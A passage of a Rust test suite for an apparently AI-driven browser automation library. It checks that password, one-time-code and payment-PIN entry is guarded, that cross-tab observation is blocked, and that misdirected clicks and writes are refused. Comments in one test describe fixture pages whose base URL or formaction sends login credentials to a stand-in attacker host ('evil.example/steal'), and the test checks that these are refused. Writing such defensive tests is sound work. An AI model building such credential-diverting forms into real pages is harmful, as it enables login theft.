    // 6a. Wrong password inside iframe keeps observation blocked.
    session.begin_sensitive_card("c_iframe_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());
    let bad_fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "wrong-pass"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_iframe_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &bad_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::FilledStayedOnPage);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());

    // 6b. Reload host and submit correct password inside iframe -> top-level navigates to /welcome and guard clears.
    let host = session.navigate(None, &fx.url("/login-iframe-host"), false).await.unwrap();
    let iframe_ref = ref_of(&host.text, "iframe");
    let frame_snap = session
        .snapshot(&SnapshotRequest {
            frame: Some(iframe_ref),
            ..SnapshotRequest::default()
        })
        .await
        .unwrap();
    let refs = [ref_of(&frame_snap.text, "Account"), ref_of(&frame_snap.text, "Password")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_iframe_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let ok_fields: Vec<_> = inspected
        .fields
        .iter()
        .zip(["owner@example.test", "frame-secret"])
        .map(|(f, v)| (f.backend, f.input_type.clone(), v.to_string()))
        .collect();
    let outcome = session
        .fill_site_login("c_iframe_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &ok_fields, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let snap = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(snap.text.contains("Welcome back"), "{}", snap.text);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn secure_card_rejects_cross_origin_form_targets_and_blocks_cross_tab_frame_snapshot() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;

    // 1. `<base href="https://evil.example/">` redirects relative form action cross-origin -> refused.
    let base_evil = session.navigate(None, &fx.url("/login-base-evil"), false).await.unwrap();
    let refs = [ref_of(&base_evil.text, "textbox \"Email\""), ref_of(&base_evil.text, "textbox \"Password\"")];
    let err = session.inspect_site_login(&refs).await.unwrap_err().to_string();
    assert!(err.contains("different origin"), "{err}");

    // 2. `<button formaction="https://evil.example/steal">` overrides form target cross-origin -> refused.
    let fa_evil = session.navigate(None, &fx.url("/login-formaction-evil"), false).await.unwrap();
    let refs = [ref_of(&fa_evil.text, "textbox \"Email\""), ref_of(&fa_evil.text, "textbox \"Password\"")];
    let err = session.inspect_site_login(&refs).await.unwrap_err().to_string();
    assert!(err.contains("different origin"), "{err}");

    // 3. Cross-tab `snapshot { tab, frame }` and cross-tab `eval` are blocked while sensitive card is active.
    let login = session.navigate(None, &fx.url("/login-with-frame"), false).await.unwrap();
    let iframe_ref = ref_of(&login.text, "iframe");
    let refs = [ref_of(&login.text, "textbox \"Email\""), ref_of(&login.text, "textbox \"Password\"")];
    let inspected = session.inspect_site_login(&refs).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_frame", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);

    let other_tab = session.open_tab().await.unwrap();
    let other_page = session.navigate(Some(&other_tab.id), &fx.url("/welcome"), false).await.unwrap();
    let other_target = session.page(Some(&other_page.tab)).unwrap();
    assert!(session.eval(&other_target, "1+1").await.is_err(), "cross-tab eval must be blocked");
    assert!(
        session
            .snapshot(&SnapshotRequest {
                tab: Some(other_page.tab.clone()),
                frame: Some(iframe_ref.clone()),
                ..SnapshotRequest::default()
            })
            .await
            .is_err(),
        "cross-tab snapshot with sensitive iframe ref must be blocked"
    );
    assert!(
        session
            .snapshot(&SnapshotRequest {
                tab: None,
                frame: Some(iframe_ref),
                ..SnapshotRequest::default()
            })
            .await
            .is_err(),
        "default-tab snapshot targeting sensitive iframe ref must be blocked"
    );
    session.end_sensitive_card("c_frame");

    // 4. Unseeded filled guard (reconnect adopt_pending timeout path) blocks same-origin observation
    // and promotes to a document guard until the tab navigates to a new document.
    session.mark_filled_unseeded(&inspected.tab, &inspected.origin);
    assert!(session.has_active_sensitive());
    assert!(
        session
            .snapshot(&SnapshotRequest {
                tab: Some(inspected.tab.clone()),
                ..SnapshotRequest::default()
            })
            .await
            .is_err(),
        "unseeded filled guard must block same-origin observation"
    );
    let after = session.navigate(Some(&inspected.tab), &fx.url("/welcome"), false).await.unwrap();
    assert!(after.text.contains("Welcome back"), "{}", after.text);
    assert!(!session.has_active_sensitive());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn secure_card_handles_mfa_secondary_verification_iframe_and_security_pin() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;

    // 1. Aliyun-style destructive action modal with same-origin MFA verification iframe:
    // sibling `<label>校验码：</label><input placeholder="6位数字">`, `<button>点击获取验证码</button>`, `<button>确定</button>`.
    let host = session.navigate(None, &fx.url("/mfa-verify-host"), false).await.unwrap();
    let del_btn = ref_of(&host.text, "button \"删除快照\"");
    let after_del = confirmed_click(&session, &del_btn).await;
    let iframe_ref = ref_of(&after_del, "iframe");
    let frame_snap = session
        .snapshot(&SnapshotRequest {
            frame: Some(iframe_ref),
            ..SnapshotRequest::default()
        })
        .await
        .unwrap();
    let otp_ref = ref_of(&frame_snap.text, "6位数字");
    assert!(act(&session, Action::Fill("123".into()), &otp_ref).await.is_err());
    let inspected = session.inspect_site_login(&[otp_ref]).await.unwrap();
    assert_eq!(inspected.fields.len(), 1);
    assert_eq!(inspected.fields[0].kind, her_browser::session::LoginFieldKind::OneTimeCode);
    assert!(inspected.fields[0].secret);
    assert!(inspected.url.ends_with("/mfa-verify-iframe"), "{}", inspected.url);
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();

    // 1a. Wrong OTP clicks `确定` (skipping `点击获取验证码`), stays on modal, keeps observation blocked.
    session.begin_sensitive_card("c_mfa_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let bad = vec![(inspected.fields[0].backend, inspected.fields[0].input_type.clone(), "000000".to_string())];
    let outcome = session
        .fill_site_login("c_mfa_bad", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &bad, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::FilledStayedOnPage);
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());

    // 1b. Reload and submit correct OTP -> clicks `确定`, removes modal iframe in-place, unlocks observation.
    let host = session.navigate(None, &fx.url("/mfa-verify-host"), false).await.unwrap();
    let del_btn = ref_of(&host.text, "button \"删除快照\"");
    let after_del = confirmed_click(&session, &del_btn).await;
    let iframe_ref = ref_of(&after_del, "iframe");
    let frame_snap = session
        .snapshot(&SnapshotRequest {
            frame: Some(iframe_ref),
            ..SnapshotRequest::default()
        })
        .await
        .unwrap();
    let otp_ref = ref_of(&frame_snap.text, "6位数字");
    let inspected = session.inspect_site_login(&[otp_ref]).await.unwrap();
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_mfa_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let ok = vec![(inspected.fields[0].backend, inspected.fields[0].input_type.clone(), "654321".to_string())];
    let outcome = session
        .fill_site_login("c_mfa_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &ok, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let after = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(after.text.contains("快照已删除"), "{}", after.text);

    // 2. Payment PIN / security password (`支付密码` on type="text" input) is classified as secret Password.
    let pay = session.navigate(None, &fx.url("/pay-pin"), false).await.unwrap();
    let pin_ref = ref_of(&pay.text, "支付密码");
    for action in [Action::Fill("123".into()), Action::Type("123".into()), Action::Press("1".into())] {
        assert!(act(&session, action, &pin_ref).await.unwrap_err().to_string().contains("Sensitive input blocked"));
    }
    let inspected = session.inspect_site_login(&[pin_ref]).await.unwrap();
    assert_eq!(inspected.fields.len(), 1);
    assert_eq!(inspected.fields[0].kind, her_browser::session::LoginFieldKind::Password);
    assert!(inspected.fields[0].secret);
    let backends: Vec<_> = inspected.fields.iter().map(|f| f.backend).collect();
    let secrets: Vec<_> = inspected.fields.iter().filter(|f| f.secret).map(|f| f.backend).collect();
    session.begin_sensitive_card("c_pin_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &backends, &secrets);
    let ok = vec![(inspected.fields[0].backend, inspected.fields[0].input_type.clone(), "884422".to_string())];
    let outcome = session
        .fill_site_login("c_pin_ok", &inspected.tab, &inspected.frame, &inspected.loader, &inspected.origin, &inspected.url, &ok, true)
        .await
        .unwrap();
    assert_eq!(outcome, her_browser::session::SiteLoginFillOutcome::SubmittedAndAdvanced);
    let after = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(after.text.contains("支付已确认"), "{}", after.text);

    // 3. Generic search box is still rejected.
    let search = session.navigate(None, &fx.url("/search-form"), false).await.unwrap();
    let q_ref = ref_of(&search.text, "搜索文章");
    assert!(session.inspect_site_login(&[q_ref]).await.is_err());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn login_form_end_to_end() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/login"), false).await.unwrap();
    assert!(opened.text.contains("heading \"Sign in\""), "{}", opened.text);
    assert_eq!(opened.title, "Sign in");
    let email = ref_of(&opened.text, "textbox \"Email\"");
    let password = ref_of(&opened.text, "textbox \"Password\"");
    let filled = act(&session, Action::Fill("ada@example.com".into()), &email).await.unwrap();
    assert!(filled.contains("Filled textbox \"Email\""), "{filled}");
    assert!(filled.contains("ada@example.com"), "the change shows the new value: {filled}");
    let error = act(&session, Action::Fill("hunter2".into()), &password).await.unwrap_err().to_string();
    assert!(error.contains("Sensitive input blocked") && !error.contains("hunter2"), "{error}");
    let page = Place::Page(session.page(None).unwrap());
    for action in [Action::Type("secret".into()), Action::Press("Control+v".into())] {
        assert!(session.act(&action, &page, &CancellationToken::new()).await.is_err());
    }
    // A second snapshot of the same document keeps the refs.
    let again = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(ref_of(&again.text, "textbox \"Email\""), email);
    assert!(again.text.contains("[type=password]") && !again.text.contains("hunter2"), "{}", again.text);
    let button = ref_of(&again.text, "button \"Continue\"");
    let button = session.element(&button).await.unwrap();
    let clicked = session.act(&Action::Click, &Place::Element(button), &CancellationToken::new()).await.unwrap();
    assert!(clicked.text.contains("Welcome back"), "the new page's snapshot follows: {}", clicked.text);
    assert!(clicked.text.contains("/welcome?email=ada%40example.com"), "{}", clicked.text);
    assert_eq!(clicked.title, "Welcome", "{}", clicked.text);
    assert!(clicked.url.starts_with(fx.url("/welcome?email=ada%40example.com").as_str()), "{}", clicked.url);
    // Refs of the old document are stale, and say why.
    let stale = session.element(&email).await.unwrap_err();
    assert!(stale.to_string().contains("before the page navigated"), "{stale}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_navigation_started_while_requests_settle_finishes_before_the_snapshot() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let timer = session.navigate(None, &fx.url("/timer"), false).await.unwrap();
    let clicked = act(&session, Action::Click, &ref_of(&timer.text, "Go")).await.unwrap();
    assert!(clicked.contains("Welcome back"), "a delayed handler must have time to navigate: {clicked}");
    let opened = session.navigate(None, &fx.url("/delayed-navigation"), false).await.unwrap();
    let button = ref_of(&opened.text, "button \"Continue\"");
    let clicked = act(&session, Action::Click, &button).await.unwrap();
    assert!(clicked.contains("Welcome back"), "the new page must finish loading: {clicked}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_approved_page_that_changed_gets_nothing() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/covered"), false).await.unwrap();
    let button = ref_of(&opened.text, "button \"Buy\"");
    // As if approved now and run after another call navigated.
    let element = session.element(&button).await.unwrap();
    session.navigate(None, &fx.url("/welcome"), false).await.unwrap();
    let err = session
        .act(&Action::Click, &Place::Element(element), &CancellationToken::new())
        .await
        .unwrap_err();
    assert!(matches!(err, BrowserError::PageChanged { .. }), "{err}");
    assert!(err.to_string().contains("nothing was sent"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_covered_button_is_not_clicked() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/covered"), false).await.unwrap();
    let button = ref_of(&opened.text, "button \"Buy\"");
    let err = act(&session, Action::Click, &button).await.unwrap_err().to_string();
    assert!(err.contains("covered by div#banner"), "{err}");
    let page = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(page.title, "Covered", "nothing was clicked");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn upload_uses_an_uncovered_point_for_a_chooser_and_never_guesses_a_file_input() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/upload-controls"), false).await.unwrap();
    let file = fx.dir.path().join("cover.jpg");
    std::fs::write(&file, b"cover").unwrap();
    let upload = Action::Upload(vec![file]);
    let cancel = CancellationToken::new();
    for (label, reason) in [("Ambiguous", "Multiple file inputs"), ("Disabled field", "disabled")] {
        let place = Place::Element(session.element(&ref_of(&page.text, label)).await.unwrap());
        let err = session.act_confirmed(&upload, &place, &cancel, None).await.unwrap_err();
        assert!(matches!(err, BrowserError::NotDispatched(_)) && err.to_string().contains(reason), "{err}");
    }
    act(&session, upload, &ref_of(&page.text, "Choose cover")).await.unwrap();
    assert_eq!(session.snapshot(&SnapshotRequest::default()).await.unwrap().title, "cover.jpg");

    // The second pre-press check fails, but the first click was already sent.
    let button = Place::Element(session.element(&ref_of(&page.text, "Disable on click")).await.unwrap());
    let err = session.act_confirmed(&Action::DoubleClick, &button, &cancel, None).await.unwrap_err();
    assert!(!matches!(err, BrowserError::NotDispatched(_)), "{err}");
    assert_eq!(session.snapshot(&SnapshotRequest::default()).await.unwrap().title, "first click");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn modal_snapshots_follow_the_visible_stack_in_paint_order() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let first = session.navigate(None, &fx.url("/modals"), false).await.unwrap();
    assert_eq!(first.text.matches("[ref=").count(), 1, "{}", first.text);
    act(&session, Action::Click, &ref_of(&first.text, "Top")).await.unwrap();
    let second = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(second.text.matches("[ref=").count(), 1, "{}", second.text);
    act(&session, Action::Click, &ref_of(&second.text, "Bottom")).await.unwrap();
    let last = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(last.text.contains("Background"), "{}", last.text);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn unnamed_icon_buttons_have_bounded_hints_without_renaming_controls() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let first = session.navigate(None, &fx.url("/icons"), false).await.unwrap();
    assert!(first.text.contains("[icon=icon-search]"), "{}", first.text);
    assert!(!first.text.contains("fa-trash") && !first.text.contains("e92"), "{}", first.text);
    act(&session, Action::Click, &ref_of(&first.text, "[icon=save]")).await.unwrap();
    assert_eq!(session.snapshot(&SnapshotRequest::default()).await.unwrap().title, "saved");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn actions_refuse_misdirected_input_and_detect_rejected_changes() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/motion"), false).await.unwrap();
    for (label, action) in [
        ("Disabled", Action::Click),
        ("Blocked", Action::Check(true)),
        ("Limited", Action::Fill("123456".into())),
        ("Redirect", Action::Fill("misdirected".into())),
        ("Moving", Action::Click),
    ] {
        let err = act(&session, action, &ref_of(&page.text, label)).await.expect_err(label);
        assert!(!err.to_string().contains("123456"));
    }
    let after = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(after.title, "Ready");
    assert!(!after.text.contains("misdirected"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn action_feedback_scopes_requests_without_exposing_paths_or_payloads() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/requests"), false).await.unwrap();
    let result = act(&session, Action::Click, &ref_of(&page.text, "Submit")).await.unwrap();
    assert!(result.contains("POST 404"), "{result}");
    assert!(!result.contains("finish without reloading"), "{result}");
    assert!(!result.contains("absent") && !result.contains("hidden") && !result.contains("secret"), "{result}");
    let logs = session.console(None, Some("error"), true).unwrap().text;
    assert!(!logs.contains("token=hidden"), "{logs}");
    let idle = act(&session, Action::Click, &ref_of(&page.text, "Idle")).await.unwrap();
    let repeated = act(&session, Action::Click, &ref_of(&page.text, "Idle")).await.unwrap();
    assert!(repeated.contains("Avoid duplicate submissions"), "{repeated}");
    assert!(!idle.contains("POST 404"), "{idle}");
    let mixed = session.eval(&session.page(None).unwrap(),
        "Promise.all(['/welcome','/absent'].map(url => fetch(url,{method:'POST'}).then(r=>r.status)))"
    ).await.unwrap();
    assert_eq!(mixed.observation.write, Some("unknown"), "{}", mixed.text);
    assert!(mixed.text.contains("Do not resubmit") && !mixed.text.contains("finish without reloading"));
    let slow = act(&session, Action::Click, &ref_of(&page.text, "Slow")).await.unwrap();
    assert!(slow.contains("1 pending"), "{slow}");
    assert!(!slow.contains("finish without reloading"), "{slow}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn provisional_prices_and_slow_subresources_need_observation() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.with_timeout(Arc::new(TestGuard), Duration::from_secs(1)).await;
    let report = session.navigate(None, &fx.url("/slow-image"), false).await.unwrap();
    assert_eq!(report.observation.readiness, "timed_out", "{}", report.text);
    assert!(report.text.contains("Report body") && report.text.contains("provisional"));
    assert!(report.observation.navigation_ms.is_some() && report.observation.first_content_ms.is_some());
    let prices = session.navigate(None, &fx.url("/prices"), false).await.unwrap();
    assert_eq!(prices.observation.readiness, "pending", "{}", prices.text);
    assert!(prices.text.contains("Old price") && prices.text.contains("Values may change"));
    let wait = session.wait(None, &her_browser::session::WaitFor::Text("Final price 60".into()), Duration::from_secs(5)).await.unwrap();
    assert!(wait.observation.verification_ms.is_some());
    let fresh = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(fresh.observation.readiness, "loaded");
    assert!(fresh.text.contains("Final price 60") && !fresh.text.contains("Old price"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn completed_writes_pair_page_evidence_with_read_only_verification() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    for (button, status) in [("Save", "POST 200"), ("Send", "POST 200"), ("Redirect", "POST 303")] {
        let page = session.navigate(None, &fx.url("/requests"), false).await.unwrap();
        let result = act(&session, Action::Click, &ref_of(&page.text, button)).await.unwrap();
        assert!(result.contains(status) && result.contains("finish without reloading"), "{result}");
        assert!(result.contains("HTTP status alone cannot confirm"), "{result}");
        assert!(result.contains("visible read-only control") && result.contains("Do not guess URLs"), "{result}");
        assert!(!result.contains("hidden") && !result.contains("secret"), "{result}");
        if button == "Save" {
            assert!(result.contains("Saved"), "{result}");
            let idle = act(&session, Action::Click, &ref_of(&page.text, "Idle")).await.unwrap();
            assert!(!idle.contains("finish without reloading") && !idle.contains(status), "{idle}");
        }
        let reopened = match button {
            "Save" => session.reload(None).await.unwrap(),
            "Send" => session.history(None, -1).await.unwrap(),
            _ => session.navigate(None, &fx.url("/requests"), false).await.unwrap(),
        };
        assert!(reopened.text.contains("Do not submit again to test persistence"), "{}", reopened.text);
        let next = session.reload(None).await.unwrap();
        assert!(!next.text.contains("test persistence"), "{}", next.text);
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_write_can_update_the_page_before_the_response_body_finishes() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/requests"), false).await.unwrap();
    let result = act(&session, Action::Click, &ref_of(&page.text, "Stream")).await.unwrap();
    assert!(result.contains("Acknowledged") && result.contains("POST 200 (headers received, body pending)"), "{result}");
    assert!(result.contains("HTTP status alone cannot confirm"), "{result}");
    let reopened = session.reload(None).await.unwrap();
    assert!(reopened.text.contains("Do not submit again to test persistence"), "{}", reopened.text);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn live_takeover_excludes_other_controllers_and_recovers_after_stop() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/cart"), false).await.unwrap();
    let button = ref_of(&page.text, "蓝色水杯");
    let (lease, _, _, mut frames) = session.start_live_view(None, 800, 600, 70).await.unwrap();
    let tab = lease.tab().to_owned();
    let frame = tokio::time::timeout(Duration::from_secs(5), frames.recv()).await.unwrap().unwrap();
    assert!(frame.width > 0 && frame.height > 0 && !frame.data.is_empty());
    assert!(session.start_live_view(Some(&tab), 800, 600, 70).await.is_err());
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());
    assert!(act(&session, Action::Click, &button).await.is_err());
    assert!(session.navigate(None, &fx.url("/orders"), false).await.is_err());
    assert!(session.reload(None).await.is_err());
    assert!(session.close_tab(&tab).await.is_err());
    assert!(session.tab_summary(Some(&tab)).await.is_err());
    drop(frames);
    // Disconnect aborts the stream pump before cleanup acquires the tab.
    assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());
    session.stop_live_view(&lease).await;
    assert!(session.tab_summary(Some(&tab)).await.is_ok());
    let resumed = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(resumed.text.contains("蓝色水杯"));
    confirmed_click(&session, &button).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn live_input_round_trips_across_reconnects_and_drops_private_console_entries() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    session.navigate(None, &fx.url("/handoff"), false).await.unwrap();
    let mut previous = None;
    // One initial takeover, then 30 reconnects with a stale lease to reject.
    for count in 1..=31 {
        let before = session.snapshot(&SnapshotRequest::default()).await.unwrap();
        let reference = ref_of(&before.text, "button");
        let approved_page = session.page(None).unwrap();
        let (lease, _, _, mut frames) = session.start_live_view(None, 640, 480, 70).await.unwrap();
        let tab = lease.tab().to_owned();
        let frame = tokio::time::timeout(Duration::from_secs(5), frames.recv()).await.unwrap().unwrap();
        assert!(act(&session, Action::Click, &reference).await.is_err());
        assert!(session.eval(&approved_page, "document.querySelector('button').click()").await.is_err());
        let x = f64::from(frame.width) / 2.0;
        let y = f64::from(frame.height) / 2.0;
        let press = || LiveInput::MouseDown { x, y, button: "left".into(), click_count: 1 };
        let release = LiveInput::MouseUp { x, y, button: "left".into(), click_count: 1 };
        if let Some(old) = previous.replace(lease.clone()) {
            assert!(session.dispatch_live_input(&old, press()).await.is_err());
            session.stop_live_view(&old).await;
            assert!(session.snapshot(&SnapshotRequest::default()).await.is_err());
        }
        session.dispatch_live_input(&lease, press()).await.unwrap();
        session.dispatch_live_input(&lease, release).await.unwrap();
        drop(frames);
        session.stop_live_view(&lease).await;
        assert!(session.dispatch_live_input(&lease, press()).await.is_err());
        let page = session.snapshot(&SnapshotRequest::default()).await.unwrap();
        assert!(page.text.contains(&format!("button \"{count}\"")), "{}", page.text);
        session.eval(&session.page(Some(&tab)).unwrap(), "console.log('after-handoff')").await.unwrap();
        let logs = session.console(None, None, true).unwrap().text;
        assert!(!logs.contains("private-log") && logs.contains("after-handoff"), "{logs}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cart_query_distinguishes_repeated_actions_and_removes_only_the_requested_item() {
    let Some(fx) = Fixture::new().await else {
        return;
    };
    let session = fx.session().await;
    session
        .navigate(None, &fx.url("/cart"), false)
        .await
        .unwrap();
    let actions = session
        .snapshot(&SnapshotRequest {
            query: Some("删除".into()),
            ..Default::default()
        })
        .await
        .unwrap();
    assert_eq!(actions.text.matches("[ref=").count(), 3, "{}", actions.text);
    let button = ref_of(&actions.text, "蓝色水杯");
    confirmed_click(&session, &button).await;
    let after = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert!(!after.text.contains("蓝色水杯"), "{}", after.text);
    assert!(
        after.text.contains("耳机") && after.text.contains("键盘"),
        "{}",
        after.text
    );
    assert_eq!(after.text.matches("[ref=").count(), 2);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn order_query_finds_the_action_before_its_label_in_a_large_table() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    session.navigate(None, &fx.url("/orders"), false).await.unwrap();
    let request = SnapshotRequest { query: Some("订单 #73".into()), ..Default::default() };
    let result = session.snapshot(&request).await.unwrap();
    assert_eq!(result.text.matches("[ref=").count(), 1, "{}", result.text);
    let button = ref_of(&result.text, "查看");
    act(&session, Action::Click, &button).await.unwrap();
    assert_eq!(session.snapshot(&request).await.unwrap().title, "73");
}

/// Run with `cargo test -p her-browser --test chrome snapshot_baseline -- --ignored --nocapture`.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "manual latency and snapshot size measurements on real Chrome"]
async fn snapshot_baseline() {
    fn content(text: &str) -> &str {
        text.split_once("<page-content")
            .unwrap()
            .1
            .split_once("</page-content>")
            .unwrap()
            .0
    }
    let fx = Fixture::new().await.expect("benchmark requires Chrome");
    let session = fx.session().await;
    for (path, query) in [
        ("/login", None),
        ("/cart", Some("删除")),
        ("/orders", Some("查看")),
        ("/orders", Some("订单 #73")),
        ("/modals", None),
        ("/icons", None),
        ("/motion", None),
        ("/requests", None),
        ("/login-iframe-host", None),
        ("/links", None),
    ] {
        session.navigate(None, &fx.url(path), false).await.unwrap();
        let request = SnapshotRequest {
            query: query.map(str::to_owned),
            ..Default::default()
        };
        let sample = session.snapshot(&request).await.unwrap();
        let mut times = Vec::new();
        for _ in 0..20 {
            let start = std::time::Instant::now();
            let report = session.snapshot(&request).await.unwrap();
            times.push(start.elapsed());
            assert_eq!(content(&report.text), content(&sample.text));
        }
        times.sort_unstable();
        let metrics = serde_json::json!({
            "path": path, "query": query, "samples": times.len(),
            "chars": content(&sample.text).chars().count(),
            "refs": sample.text.matches("[ref=").count(),
            "p50_us": times[9].as_micros(), "p95_us": times[18].as_micros(),
        });
        eprintln!("snapshot_baseline {metrics}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_div_that_looks_clickable_gets_a_ref_and_clicks() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/clickable"), false).await.unwrap();
    let card = ref_of(&opened.text, "clickable \"Open the report\"");
    assert_eq!(opened.text.matches("[ref=").count(), 2, "the button's wrapper gets none: {}", opened.text);
    assert!(!opened.text.contains("Plain text\" [ref="), "{}", opened.text);
    act(&session, Action::Click, &card).await.unwrap();
    let page = session.snapshot(&SnapshotRequest::default()).await.unwrap();
    assert_eq!(page.title, "opened");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn dialogs_console_and_text_mode() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/dialogs"), false).await.unwrap();
    let ask = ref_of(&opened.text, "button \"Ask\"");
    let result = act(&session, Action::Click, &ask).await.unwrap();
    assert!(result.contains("alert dialog was shown and accepted: \"hello\""), "{result}");
    assert!(result.contains("confirm dialog was shown and dismissed: \"Delete everything?\""), "{result}");
    assert!(result.contains("\"no\""), "confirm answered no: {result}");

    let opened = session.navigate(None, &fx.url("/console"), false).await.unwrap();
    let broken = act(&session, Action::Click, &ref_of(&opened.text, "button \"Break\"")).await.unwrap();
    assert!(broken.contains("2 new console errors"), "{broken}");
    let console = session.console(None, Some("error"), false).unwrap();
    assert!(console.text.contains("boom from page") && console.text.contains("uncaught one"), "{}", console.text);
    assert!(console.text.contains("<page-content"), "console text is page content");
    assert!(session.console(None, None, false).unwrap().text.contains("No new console messages"));

    session.navigate(None, &fx.url("/links"), false).await.unwrap();
    let text = session
        .snapshot(&SnapshotRequest {
            mode: SnapshotMode::Text,
            ..SnapshotRequest::default()
        })
        .await
        .unwrap();
    assert!(text.text.contains("# Article"), "{}", text.text);
    let link = ref_of(&text.text, "link to welcome");
    let followed = act(&session, Action::Click, &link).await.unwrap();
    assert!(followed.contains("Welcome back"), "{followed}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn page_made_navigation_to_a_refused_domain_is_blocked() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
